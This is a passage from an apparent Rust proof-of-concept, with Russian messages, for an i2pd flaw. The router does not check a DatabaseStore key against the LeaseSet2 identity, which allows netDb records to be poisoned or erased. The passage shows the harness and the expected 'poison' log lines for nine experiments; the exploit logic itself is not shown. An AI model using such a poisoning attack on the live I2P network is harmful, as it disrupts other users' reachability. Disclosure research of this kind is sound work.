        &lookup(pool, &i2pd, victim4.ident, ours)
            .await
            .expect("lookup F"),
        None,
        "запись стёрта типом 5 без сверки identity и published",
    );
}

#[tokio::main]
async fn main() {
    init_tracing();
    let args = parse_args();
    println!("=== POC: i2pd не сверяет ключ DatabaseStore с identity LeaseSet2 ===");

    let (pool, i2pd, ours) = prepare(&args).await;
    experiments(&args, &pool, i2pd, ours).await;

    let _ = pool.close(&i2pd).await;
    print_expectations();
}

/// Что должно быть в логе стенда, если POC сработал.
fn print_expectations() {
    println!();
    println!("=== Что должно быть в логе i2pd ===");
    println!("NetDb: Store request: LeaseSet2 of type 3 for <K>");
    println!("NetDb: LeaseSet2 updated: <K>                                    <-- poison");
    println!("NetDb: Requested LeaseSet <K> found                              <-- опыт 1");
    println!("NetDb: Requested LeaseSet not found for <A.ident>                <-- опыт 2");
    println!(
        "NetDb: Requested LeaseSet <K> found                              <-- опыт 3: всё ещё poison"
    );
    println!("NetDb: LeaseSet2 updated: <B.ident>                              <-- опыт 4");
    println!("NetDb: Unpublished or expired or future LeaseSet2 received: <B.ident>  <-- опыт 5");
    println!("NetDb: Requested LeaseSet not found for <B.ident>                <-- опыт 5");
    println!(
        "NetDb: LeaseSet added: <C.ident>                                 <-- опыт 6: LS1 под чужим ключом"
    );
    println!("NetDb: Unpublished or expired or future LeaseSet2 received: <K>   <-- опыт 7");
    println!("NetDb: Requested LeaseSet not found for <K>                      <-- опыт 7");
    println!("NetDb: Store request: LeaseSet2 of type 5 for <D.ident>          <-- опыт 8");
    println!(
        "NetDb: LeaseSet2 updated: <D.ident>                              <-- тип 5 вытеснил LS2"
    );
    println!(
        "NetDb: Unpublished or expired or future LeaseSet2 received: <F.ident>  <-- опыт 9: тип 5 стёр LS2"
    );
    println!();
    println!("grep -a \"LeaseSet\\|Store request\" {DEFAULT_LOG} | tail -40");
}
